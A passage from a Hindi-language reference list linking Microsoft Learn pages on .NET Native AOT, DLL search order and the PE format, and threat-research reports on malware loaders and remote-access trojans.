- [27] [माइक्रोसॉफ्ट लर्न – Native AOT के साथ नेटिव लाइब्रेरी बनाना](https://learn.microsoft.com/en-us/dotnet/core/deploying/native-aot/libraries)
- [28] [माइक्रोसॉफ्ट लर्न – Native AOT के साथ नेटिव एक्सपोर्ट](https://learn.microsoft.com/en-us/dotnet/core/deploying/native-aot/interop#native-exports)
- [29] [माइक्रोसॉफ्ट लर्न – ModuleInitializerAttribute](https://learn.microsoft.com/en-us/dotnet/api/system.runtime.compilerservices.moduleinitializerattribute?view=net-7.0)
- [30] [माइक्रोसॉफ्ट लर्न – डायनामिक-लिंक लाइब्रेरी का सर्च ऑर्डर](https://learn.microsoft.com/en-us/windows/win32/dlls/dynamic-link-library-search-order)
- [31] [माइक्रोसॉफ्ट लर्न – PE फ़ॉर्मैट](https://learn.microsoft.com/en-us/windows/win32/debug/pe-format)
- [32] [फोर्टीगार्ड लैब्स – वैध सॉफ़्टवेयर में एम्बेड किए गए SectopRAT वैरिएंट का पता लगाना](https://www.fortinet.com/blog/threat-research/uncovering-a-sectoprat-variant-embedded-in-legitimate-software)
- [33] [मैंडिएंट – LIGHTSHOW की चोरी (भाग एक)](https://cloud.google.com/blog/topics/threat-intelligence/lightshow-north-korea-unc2970/)
- [34] [कैस्पर्स्की सिक्योरलिस्ट – ऑपरेशन फ्लैशहोल](https://securelist.com/lazarus-operation-flashhole/121541/)
- [35] [कैस्पर्स्की सिक्योरलिस्ट – NetamLoader का XAML-आधारित .NET लोडिंग फ़्रेमवर्क](https://securelist.com/netamloader/121676)
- [36] [ESET रिसर्च – SlippyNunchucks ने Sogou इनपुट मेथड के ब्रांड प्रचार तंत्र को हाईजैक किया](https://welivesecurity.com/en/eset-research/slippynunchucks-hijacks-sogou-input-methods-brand-promotion-mechanism-to-distribute-malware)
- [37] [इकाई 42 – QUIC और Covert: HTTP/3-संचालित नए RAT दक्षिण-पूर्व एशियाई सरकारों को निशाना बनाते हैं](https://unit42.paloaltonetworks.com/custom-rats-target-southeast-asia-governments)
